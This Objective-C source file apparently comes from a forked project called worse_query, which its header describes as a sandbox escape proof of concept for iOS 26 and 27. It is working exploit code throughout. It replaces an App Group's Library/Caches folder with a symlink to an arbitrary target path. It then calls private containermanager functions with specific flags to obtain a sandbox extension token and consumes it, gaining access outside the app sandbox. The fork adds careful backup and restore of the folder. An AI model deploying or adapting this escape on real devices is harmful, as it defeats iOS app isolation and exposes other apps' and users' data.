//
//  worse_query.m
//  worse_query
//
//  Created by Taj C on 8/20/26.
//

/*
     worse_query - A sandbox escape PoC for iOS 26 and 27, again.
     Copyright (C) 2026 Taj C (forcequit)

     This program is free software: you can redistribute it and/or modify
     it under the terms of the GNU General Public License as published by
     the Free Software Foundation, either version 3 of the License, or
     (at your option) any later version.

     This program is distributed in the hope that it will be useful,
     but WITHOUT ANY WARRANTY; without even the implied warranty of
     MERCHANTABILITY or FITNESS FOR A PARTICULAR PURPOSE.  See the
     GNU General Public License for more details.

     You should have received a copy of the GNU General Public License
     along with this program.  If not, see <https://www.gnu.org/licenses/>.
*/

// Copied from forcequitOS/worse_query (main). The escape itself — the magic
// flags, the private symbols, part 3, class 7 — is untouched; changing any of
// them turns it into a different, unverified exploit. If upstream moves,
// re-copy that part by hand.
//
// One deliberate difference from upstream: the App Group's `Library/Caches` is
// no longer deleted and recreated around the query. Upstream removes the folder
// outright, which throws away whatever else in the same group was using it —
// another app's caches, our own, and the folder's ownership/mode. This version
// moves it aside to a sibling name, installs the symlink, and puts the original
// back afterwards; if another process swaps the link out mid-query, the original
// stays in the backup name and the call fails instead of deleting it. The idea
// and the inode check follow WCLab (https://github.com/huami1314/WCLab, GPL-3.0).

#import <Foundation/Foundation.h>
#include <dlfcn.h>
#include <stdlib.h>
#include <xpc/xpc.h>
#include <sys/stat.h>
#include "worse_query.h"

typedef void *(*container_query_create_fn)(void);
typedef void (*container_query_set_class_fn)(void *, uint64_t);
typedef void (*container_query_set_identifiers_fn)(void *, xpc_object_t);
typedef void (*container_query_set_flags_fn)(void *, uint64_t);
typedef void (*container_query_set_part_fn)(void *, uint64_t);
typedef void *(*container_query_get_single_result_fn)(void *);
typedef void (*container_query_free_fn)(void *);
typedef char *(*container_copy_sandbox_token_fn)(void *);
typedef int64_t (*sandbox_extension_consume_fn)(const char *);
typedef int (*sandbox_extension_release_fn)(int64_t);

// The swap below touches a folder other processes in the same group may be
// using, so the window has to be serialised inside this process. It is
// recursive: a query can be re-entered from a completion block on the same
// thread.
static NSRecursiveLock *wq_swap_lock(void) {
    static NSRecursiveLock *lock;
    static dispatch_once_t once;
    dispatch_once(&once, ^{ lock = [NSRecursiveLock new]; });
    return lock;
}

// Put `caches` back the way it was, and say whether that worked.
//
// Only the entry this call created is removed: if the link was replaced (or the
// path rewritten) by anybody else, it is left exactly as that process left it
// and the call fails — a wrong entry under Library/Caches is the other app's
// business, not ours to delete.
static BOOL wq_restore_caches(NSURL *caches, NSURL *backup, BOOL hadOriginal,
                              const struct stat *installedLink, BOOL installed,
                              NSError **error) {
    NSFileManager *files = NSFileManager.defaultManager;
    if (installed) {
        struct stat current;
        if (lstat(caches.fileSystemRepresentation, &current) == 0) {
            if (!S_ISLNK(current.st_mode) ||
                current.st_dev != installedLink->st_dev ||
                current.st_ino != installedLink->st_ino) {
                if (error) *error = [NSError errorWithDomain:NSPOSIXErrorDomain code:EBUSY
                                                    userInfo:@{NSFilePathErrorKey: backup.path}];
                return NO;
            }
            if (![files removeItemAtURL:caches error:error]) return NO;
        } else if (errno != ENOENT) {
            if (error) *error = [NSError errorWithDomain:NSPOSIXErrorDomain code:errno
                                                userInfo:@{NSFilePathErrorKey: caches.path}];
            return NO;
        }
    }
    if (hadOriginal) {
        return [files moveItemAtURL:backup toURL:caches error:error];
    }
    // Nothing was there before; leaving no Caches behind would be a change we
    // made, so recreate the empty folder the query expected.
    if ([files createDirectoryAtURL:caches withIntermediateDirectories:NO
                         attributes:nil error:error]) return YES;
    return [files fileExistsAtPath:caches.path];
}

// Move Caches aside, point it at `target`, run `operation`, put it back.
//
// Returns NO when the folder could not be restored; `outResult` then holds the
// query's own result only if the query actually ran, and the caller is expected
// to release that handle. A failure here means the group's Library is not in the
// state the caller left it, which is worth a distinct return code.
static BOOL wq_with_caches_link(NSString *cachesPath, NSString *target,
                                int64_t (^operation)(void), int64_t *outResult,
                                NSError **error) {
    [wq_swap_lock() lock];
    NSFileManager *files = NSFileManager.defaultManager;
    NSURL *caches = [NSURL fileURLWithPath:cachesPath];

    struct stat original;
    BOOL hadOriginal = lstat(caches.fileSystemRepresentation, &original) == 0;
    if (!hadOriginal && errno != ENOENT) {
        NSError *failure = [NSError errorWithDomain:NSPOSIXErrorDomain code:errno
                                           userInfo:@{NSFilePathErrorKey: cachesPath}];
        [wq_swap_lock() unlock];
        if (error) *error = failure;
        return NO;
    }

    NSURL *backup = [[caches URLByDeletingLastPathComponent]
        URLByAppendingPathComponent:[NSString stringWithFormat:@".worsquery-caches-%@.backup",
                                                                NSUUID.UUID.UUIDString]];
    NSError *setupError = nil;
    if (hadOriginal && ![files moveItemAtURL:caches toURL:backup error:&setupError]) {
        [wq_swap_lock() unlock];
        if (error) *error = setupError;
        return NO;
    }

    BOOL linked = [files createSymbolicLinkAtPath:caches.path withDestinationPath:target
                                            error:&setupError];
    struct stat installedLink = {0};
    BOOL identified = NO;
    if (linked) {
        if (lstat(caches.fileSystemRepresentation, &installedLink) != 0) {
            setupError = [NSError errorWithDomain:NSPOSIXErrorDomain code:errno
                                         userInfo:@{NSFilePathErrorKey: cachesPath}];
        } else if (!S_ISLNK(installedLink.st_mode)) {
            // Something else is already there; the query would sign the wrong
            // path, so do not run it.
            setupError = [NSError errorWithDomain:NSPOSIXErrorDomain code:EBUSY
                                         userInfo:@{NSFilePathErrorKey: cachesPath}];
        } else {
            identified = YES;
        }
    }

    NSError *restoreError = nil;
    @try {
        if (identified && outResult) *outResult = operation();
    } @finally {
        // The folder goes back even when the query threw: the link must not
        // outlive the call that installed it.
        BOOL restored = wq_restore_caches(caches, backup, hadOriginal,
                                          &installedLink, linked, &restoreError);
        if (error) *error = restored ? setupError : restoreError;
        [wq_swap_lock() unlock];
    }
    // Only a swap that both ran the query and left the folder as it was counts
    // as success; a broken Library/Caches is reported as its own failure.
    return identified && (restoreError == nil);
}

// So, who's ready for round two?
int64_t worse_query(NSString *target, NSString *group, bool alt_flags, bool create_dir) {
    // Check if the target exists
    if (!create_dir) {
        struct stat st;
        if (lstat(target.fileSystemRepresentation, &st) != 0) return -255; // Nothing exists at this path, and create_dir is false
    }

    // Get the App Group's path
    // An App Group identifier you control is required for this
    NSFileManager *files = [NSFileManager defaultManager];
    NSURL *groupRoot = [files containerURLForSecurityApplicationGroupIdentifier: group];
    if (!groupRoot) return -1; // App Group doesn't exist or we can't access it
    NSString *caches = [[groupRoot URLByAppendingPathComponent: @"Library/Caches"] path];

    // Resolve functions
    void *mgr = dlopen("/usr/lib/system/libsystem_containermanager.dylib", RTLD_NOW | RTLD_LOCAL);
    if (!mgr) return -2; // dlopen failed?

    container_query_create_fn query_create = (container_query_create_fn)dlsym(mgr, "container_query_create");
    container_query_set_class_fn query_set_class = (container_query_set_class_fn)dlsym(mgr, "container_query_set_class");
    container_query_set_identifiers_fn query_set_group_identifiers = (container_query_set_identifiers_fn)dlsym(mgr, "container_query_set_group_identifiers");
    container_query_set_flags_fn query_set_flags = (container_query_set_flags_fn)dlsym(mgr, "container_query_operation_set_flags");
    container_query_set_part_fn query_set_part = (container_query_set_part_fn)dlsym(mgr, "container_query_operation_set_part");
    container_query_get_single_result_fn query_get_single_result = (container_query_get_single_result_fn)dlsym(mgr, "container_query_get_single_result");
    container_query_free_fn query_free = (container_query_free_fn)dlsym(mgr, "container_query_free");
    container_copy_sandbox_token_fn copy_sandbox_token = (container_copy_sandbox_token_fn)dlsym(mgr, "container_copy_sandbox_token");
    sandbox_extension_consume_fn consume_extension = (sandbox_extension_consume_fn)dlsym(RTLD_DEFAULT, "sandbox_extension_consume");
    if (!query_create || !query_set_class || !query_set_group_identifiers || !query_set_flags || !query_set_part || !query_get_single_result || !query_free || !copy_sandbox_token || !consume_extension) {
        dlclose(mgr);
        return -2; // Failed to resolve a function (unsupported OS)
    }

    // Create query
    void *query = query_create();
    if (!query) {
        dlclose(mgr);
        return -3; // Failed to create query
    }

    // Set up query
    xpc_object_t identifier;
    query_set_class(query, 7); // We're only using class 7 here (appGroup), which goes to containermanagerd
    identifier = xpc_string_create(group.UTF8String);
    query_set_group_identifiers(query, identifier);
    query_set_part(query, 3); // The query's part sets our base path, part 3 is Library/Caches
    if (alt_flags) {
        query_set_flags(query, 0x0000000800000000ULL); // Accessing App Group containers on iOS 26.x needs different flags, for whatever reason
    } else {
        query_set_flags(query, 0x0000008000000000ULL);
    }

    // Caches points at the target for exactly as long as the query runs, and
    // whatever was there before is put back afterwards. Upstream deleted the
    // folder instead; that threw away the rest of the group's caches and its
    // ownership, and left nothing to restore if the query happened to fail.
    int64_t handle = -4;
    NSError *cacheError = nil;
    BOOL clean = wq_with_caches_link(caches, target, ^int64_t {
        // Send our query over, with the link still in place.
        void *result = query_get_single_result(query);
        if (!result) return (int64_t)-5; // Query rejected by containermanagerd
        char *token = copy_sandbox_token(result);
        if (!token) return (int64_t)-6; // Kernel refused to issue a sandbox extension
        int64_t consumed = consume_extension(token);
        free(token);
        return consumed;
    }, &handle, &cacheError);

    query_free(query);
    dlclose(mgr);

    if (!clean) {
        // The link could not be installed, or could not be taken back out: say
        // so rather than hand back an extension for a group that is now in a
        // state nobody expects.
        NSLog(@"[worse_query] caches swap/restore failed: %@", cacheError.localizedDescription ?: @"unknown");
        if (handle >= 0) worse_query_release(handle);
        return -4;
    }

    return handle;
}

// You should probably call this when you're done
void worse_query_release(int64_t handle) {
    if (handle < 0) return;
    sandbox_extension_release_fn release_extension = (sandbox_extension_release_fn)dlsym(RTLD_DEFAULT, "sandbox_extension_release");
    if (release_extension) release_extension(handle);
}
